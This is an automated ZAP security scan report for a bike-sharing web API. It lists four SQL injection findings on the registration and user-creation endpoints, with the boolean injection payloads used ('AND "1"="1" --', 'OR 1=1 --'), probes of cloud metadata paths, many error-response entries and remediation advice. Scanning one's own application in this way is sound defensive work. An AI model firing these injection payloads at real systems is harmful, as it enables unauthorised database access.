# ZAP Scanning Report

ZAP by [Checkmarx](https://checkmarx.com/).


## Summary of Alerts

| Risk Level | Number of Alerts |
| --- | --- |
| High | 1 |
| Medium | 0 |
| Low | 3 |
| Informational | 3 |




## Insights

| Level | Reason | Site | Description | Statistic |
| --- | --- | --- | --- | --- |
| Medium | Exceeded High | http://frontend | Percentage of responses with status code 4xx | 99 % |
| Info | Informational | http://frontend | Percentage of responses with status code 2xx | 1 % |
| Info | Informational | http://frontend | Percentage of responses with status code 5xx | 1 % |
| Info | Informational | http://frontend | Percentage of endpoints with content type application/json | 3 % |
| Info | Informational | http://frontend | Percentage of endpoints with content type application/problem+json | 94 % |
| Info | Informational | http://frontend | Percentage of endpoints with content type text/html | 1 % |
| Info | Informational | http://frontend | Percentage of endpoints with method DELETE | 2 % |
| Info | Informational | http://frontend | Percentage of endpoints with method GET | 54 % |
| Info | Informational | http://frontend | Percentage of endpoints with method PATCH | 2 % |
| Info | Informational | http://frontend | Percentage of endpoints with method POST | 38 % |
| Info | Informational | http://frontend | Percentage of endpoints with method PUT | 2 % |
| Info | Informational | http://frontend | Count of total endpoints | 596    |







## Alerts

| Name | Risk Level | Number of Instances |
| --- | --- | --- |
| SQL Injection | High | 4 |
| A Server Error response code was returned by the server | Low | 1 |
| Timestamp Disclosure - Unix | Low | 1 |
| Unexpected Content-Type was returned | Low | 12 |
| A Client Error response code was returned by the server | Informational | 629 |
| Authentication Request Identified | Informational | 2 |
| Non-Storable Content | Informational | Systemic |




## Alert Detail



### [ SQL Injection ](https://www.zaproxy.org/docs/alerts/40018/)



##### High (Medium)

### Description

SQL injection may be possible.

* URL: http://frontend/api/auth/register
  * Node Name: `http://frontend/api/auth/register ()({nombre,apellido,email,password,dni,telefono})`
  * Method: `POST`
  * Parameter: `dni`
  * Attack: `John Doe" AND "1"="1" -- `
  * Evidence: ``
  * Other Info: `The page results were successfully manipulated using the boolean conditions [John Doe" AND "1"="1" -- ] and [John Doe" AND "1"="2" -- ]
The parameter value being modified was stripped from the HTML output for the purposes of the comparison.
Data was returned for the original parameter.
The vulnerability was detected by successfully restricting the data originally returned, by manipulating the parameter.`
* URL: http://frontend/api/auth/register
  * Node Name: `http://frontend/api/auth/register ()({nombre,apellido,email,password,dni,telefono})`
  * Method: `POST`
  * Parameter: `email`
  * Attack: `zaproxy@example.com" AND "1"="1" -- `
  * Evidence: ``
  * Other Info: `The page results were successfully manipulated using the boolean conditions [zaproxy@example.com" AND "1"="1" -- ] and [zaproxy@example.com" AND "1"="2" -- ]
The parameter value being modified was stripped from the HTML output for the purposes of the comparison.
Data was returned for the original parameter.
The vulnerability was detected by successfully restricting the data originally returned, by manipulating the parameter.`
* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios ()({nombre,apellido,email,password,dni,telefono,rol})`
  * Method: `POST`
  * Parameter: `dni`
  * Attack: `John Doe" AND "1"="1" -- `
  * Evidence: ``
  * Other Info: `The page results were successfully manipulated using the boolean conditions [John Doe" AND "1"="1" -- ] and [John Doe" AND "1"="2" -- ]
The parameter value being modified was stripped from the HTML output for the purposes of the comparison.
Data was returned for the original parameter.
The vulnerability was detected by successfully restricting the data originally returned, by manipulating the parameter.`
* URL: http://frontend/api/usuarios
  * Node Name: `http://frontend/api/usuarios ()({nombre,apellido,email,password,dni,telefono,rol})`
  * Method: `POST`
  * Parameter: `email`
  * Attack: `zaproxy@example.com OR 1=1 -- `
  * Evidence: ``
  * Other Info: `The page results were successfully manipulated using the boolean conditions [zaproxy@example.com AND 1=1 -- ] and [zaproxy@example.com OR 1=1 -- ]
The parameter value being modified was stripped from the HTML output for the purposes of the comparison.
Data was NOT returned for the original parameter.
The vulnerability was detected by successfully retrieving more data than originally returned, by manipulating the parameter.`


Instances: 4

### Solution

Do not trust client side input, even if there is client side validation in place.
In general, type check all data on the server side.
If the application uses JDBC, use PreparedStatement or CallableStatement, with parameters passed by '?'
If the application uses ASP, use ADO Command Objects with strong type checking and parameterized queries.
If database Stored Procedures can be used, use them.
Do *not* concatenate strings into queries in the stored procedure, or use 'exec', 'exec immediate', or equivalent functionality!
Do not create dynamic SQL queries using simple string concatenation.
Escape all data received from the client.
Apply an 'allow list' of allowed characters, or a 'deny list' of disallowed characters in user input.
Apply the principle of least privilege by using the least privileged database user possible.
In particular, avoid using the 'sa' or 'db-owner' database users. This does not eliminate SQL injection, but minimizes its impact.
Grant the minimum database access that is necessary for the application.

### Reference


* [ https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html ](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)


#### CWE Id: [ 89 ](https://cwe.mitre.org/data/definitions/89.html)


#### WASC Id: 19

#### Source ID: 1

### [ A Server Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Low (High)

### Description

A response code of 503 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://frontend/api/pagos/10/checkout
  * Node Name: `http://frontend/api/pagos/10/checkout`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `503`
  * Other Info: ``


Instances: 1

### Solution



### Reference



#### CWE Id: [ 388 ](https://cwe.mitre.org/data/definitions/388.html)


#### WASC Id: 20

#### Source ID: 4

### [ Timestamp Disclosure - Unix ](https://www.zaproxy.org/docs/alerts/10096/)



##### Low (Low)

### Description

A timestamp was disclosed by the application/web server. - Unix

* URL: http://frontend/api/auth/me
  * Node Name: `http://frontend/api/auth/me`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `1796612830`
  * Other Info: `1796612830, which evaluates to: 2026-12-07 03:07:10.`


Instances: 1

### Solution

Manually confirm that the timestamp data is not sensitive, and that the data cannot be aggregated to disclose exploitable patterns.

### Reference


* [ https://cwe.mitre.org/data/definitions/200.html ](https://cwe.mitre.org/data/definitions/200.html)


#### CWE Id: [ 497 ](https://cwe.mitre.org/data/definitions/497.html)


#### WASC Id: 13

#### Source ID: 3

### [ Unexpected Content-Type was returned ](https://www.zaproxy.org/docs/alerts/100001/)



##### Low (High)

### Description

A Content-Type of text/html was returned by the server.
This is not one of the types expected to be returned by an API.
Raised by the 'Alert on Unexpected Content Types' script

* URL: http://frontend
  * Node Name: `http://frontend`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/
  * Node Name: `http://frontend/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/183835524590342044
  * Node Name: `http://frontend/183835524590342044`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/7580801556337821273
  * Node Name: `http://frontend/7580801556337821273`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/api
  * Node Name: `http://frontend/api`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/computeMetadata/v1/
  * Node Name: `http://frontend/computeMetadata/v1/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/latest/meta-data/
  * Node Name: `http://frontend/latest/meta-data/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/metadata/instance
  * Node Name: `http://frontend/metadata/instance ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/metadata/v1
  * Node Name: `http://frontend/metadata/v1 ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/opc/v1/instance/
  * Node Name: `http://frontend/opc/v1/instance/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/opc/v2/instance/
  * Node Name: `http://frontend/opc/v2/instance/ ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``
* URL: http://frontend/openstack/latest/meta_data.json
  * Node Name: `http://frontend/openstack/latest/meta_data.json ()({motivo})`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `text/html`
  * Other Info: ``


Instances: 12

### Solution



### Reference




#### Source ID: 4

### [ A Client Error response code was returned by the server ](https://www.zaproxy.org/docs/alerts/100000/)



##### Informational (High)

### Description

A response code of 403 was returned by the server.
This may indicate that the application is failing to handle unexpected input correctly.
Raised by the 'Alert on HTTP Response Code Error' script

* URL: http://frontend/api/almacenes/10
  * Node Name: `http://frontend/api/almacenes/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/almacenes/10/
  * Node Name: `http://frontend/api/almacenes/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10
  * Node Name: `http://frontend/api/bicicletas/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/bicicletas/10/
  * Node Name: `http://frontend/api/bicicletas/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10
  * Node Name: `http://frontend/api/estaciones/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/estaciones/10/
  * Node Name: `http://frontend/api/estaciones/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/membresias/10
  * Node Name: `http://frontend/api/membresias/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/membresias/10/
  * Node Name: `http://frontend/api/membresias/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/10
  * Node Name: `http://frontend/api/suscripciones/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/suscripciones/10/
  * Node Name: `http://frontend/api/suscripciones/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10
  * Node Name: `http://frontend/api/usuarios/10`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/usuarios/10/
  * Node Name: `http://frontend/api/usuarios/10/`
  * Method: `DELETE`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/
  * Node Name: `http://frontend/api/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/8386971277663286815
  * Node Name: `http://frontend/api/8386971277663286815`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin
  * Node Name: `http://frontend/api/admin`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/
  * Node Name: `http://frontend/api/admin/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/3187608820725671102
  * Node Name: `http://frontend/api/admin/3187608820725671102`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones
  * Node Name: `http://frontend/api/admin/acciones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/
  * Node Name: `http://frontend/api/admin/acciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/6787188368515683997
  * Node Name: `http://frontend/api/admin/acciones/6787188368515683997`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes
  * Node Name: `http://frontend/api/admin/acciones/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/724864560316615046
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/724864560316615046`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/10/actuator/health
  * Node Name: `http://frontend/api/admin/acciones/anclajes/10/actuator/health`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/anclajes/5902769141182172477
  * Node Name: `http://frontend/api/admin/acciones/anclajes/5902769141182172477`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos
  * Node Name: `http://frontend/api/admin/acciones/pagos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/
  * Node Name: `http://frontend/api/admin/acciones/pagos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10
  * Node Name: `http://frontend/api/admin/acciones/pagos/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/10/8926389842270069117
  * Node Name: `http://frontend/api/admin/acciones/pagos/10/8926389842270069117`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/pagos/7904848041587039701
  * Node Name: `http://frontend/api/admin/acciones/pagos/7904848041587039701`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes
  * Node Name: `http://frontend/api/admin/acciones/strikes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/
  * Node Name: `http://frontend/api/admin/acciones/strikes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10
  * Node Name: `http://frontend/api/admin/acciones/strikes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/10/4142286063494266561
  * Node Name: `http://frontend/api/admin/acciones/strikes/10/4142286063494266561`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/strikes/8260070024184697456
  * Node Name: `http://frontend/api/admin/acciones/strikes/8260070024184697456`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios
  * Node Name: `http://frontend/api/admin/acciones/usuarios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/
  * Node Name: `http://frontend/api/admin/acciones/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/10/471103328417838765
  * Node Name: `http://frontend/api/admin/acciones/usuarios/10/471103328417838765`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/usuarios/8751572544548955537
  * Node Name: `http://frontend/api/admin/acciones/usuarios/8751572544548955537`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes
  * Node Name: `http://frontend/api/admin/acciones/viajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/
  * Node Name: `http://frontend/api/admin/acciones/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10
  * Node Name: `http://frontend/api/admin/acciones/viajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/10/6661185923192992873
  * Node Name: `http://frontend/api/admin/acciones/viajes/10/6661185923192992873`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/acciones/viajes/4120639816494151146
  * Node Name: `http://frontend/api/admin/acciones/viajes/4120639816494151146`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/auditoria%3Fentidad=entidad&accion=accion&entidadId=http%253A%252F%252Fwww.google.com%252F&q=q&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/auditoria (accion,entidad,entidadId,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/auditoria%3Fentidad=entidad&accion=accion&entidadId=10&q=q&pagina=0&tamano=50
  * Node Name: `http://frontend/api/admin/auditoria (accion,entidad,entidadId,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/auditoria/
  * Node Name: `http://frontend/api/admin/auditoria/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/buscar%3Fq=q
  * Node Name: `http://frontend/api/admin/buscar (q)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/buscar/
  * Node Name: `http://frontend/api/admin/buscar/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones
  * Node Name: `http://frontend/api/admin/cupones`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/
  * Node Name: `http://frontend/api/admin/cupones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10
  * Node Name: `http://frontend/api/admin/cupones/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/
  * Node Name: `http://frontend/api/admin/cupones/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/10/4611373529977959795
  * Node Name: `http://frontend/api/admin/cupones/10/4611373529977959795`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/cupones/5907565106650543817
  * Node Name: `http://frontend/api/admin/cupones/5907565106650543817`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `405`
  * Other Info: ``
* URL: http://frontend/api/admin/datos
  * Node Name: `http://frontend/api/admin/datos`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/
  * Node Name: `http://frontend/api/admin/datos/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/1516423052098368960
  * Node Name: `http://frontend/api/admin/datos/1516423052098368960`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/suscripciones%3Festado=http%253A%252F%252Fwww.google.com%252F&q=q&pagina=0&tamano=25
  * Node Name: `http://frontend/api/admin/datos/suscripciones (estado,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/suscripciones%3Festado=ACTIVA&q=q&pagina=0&tamano=25
  * Node Name: `http://frontend/api/admin/datos/suscripciones (estado,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/suscripciones/
  * Node Name: `http://frontend/api/admin/datos/suscripciones/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/viajes%3FenCurso=true&excedio=true&q=q&desde=desde&hasta=hasta&pagina=0&tamano=25
  * Node Name: `http://frontend/api/admin/datos/viajes (desde,enCurso,excedio,hasta,pagina,q,tamano)`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `400`
  * Other Info: ``
* URL: http://frontend/api/admin/datos/viajes/
  * Node Name: `http://frontend/api/admin/datos/viajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas
  * Node Name: `http://frontend/api/admin/fichas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/
  * Node Name: `http://frontend/api/admin/fichas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/4965367204237569819
  * Node Name: `http://frontend/api/admin/fichas/4965367204237569819`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas
  * Node Name: `http://frontend/api/admin/fichas/bicicletas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/10
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/10/
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/bicicletas/9154925269965004860
  * Node Name: `http://frontend/api/admin/fichas/bicicletas/9154925269965004860`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios
  * Node Name: `http://frontend/api/admin/fichas/usuarios`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/
  * Node Name: `http://frontend/api/admin/fichas/usuarios/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/10
  * Node Name: `http://frontend/api/admin/fichas/usuarios/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/10/
  * Node Name: `http://frontend/api/admin/fichas/usuarios/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/fichas/usuarios/7067972640639484591
  * Node Name: `http://frontend/api/admin/fichas/usuarios/7067972640639484591`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota
  * Node Name: `http://frontend/api/admin/flota`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/
  * Node Name: `http://frontend/api/admin/flota/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/4092073687687089450
  * Node Name: `http://frontend/api/admin/flota/4092073687687089450`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias
  * Node Name: `http://frontend/api/admin/flota/inconsistencias`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `403`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/4019717724962772724
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/4019717724962772724`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/10/2322635735849080742
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/10/2322635735849080742`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/anclajes/3873391014115986456
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/anclajes/3873391014115986456`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
* URL: http://frontend/api/admin/flota/inconsistencias/bicicletas/
  * Node Name: `http://frontend/api/admin/flota/inconsistencias/bicicletas/`
  * Method: `GET`
  * Parameter: ``
  * Attack: ``
  * Evidence: `404`
  * Other Info: ``
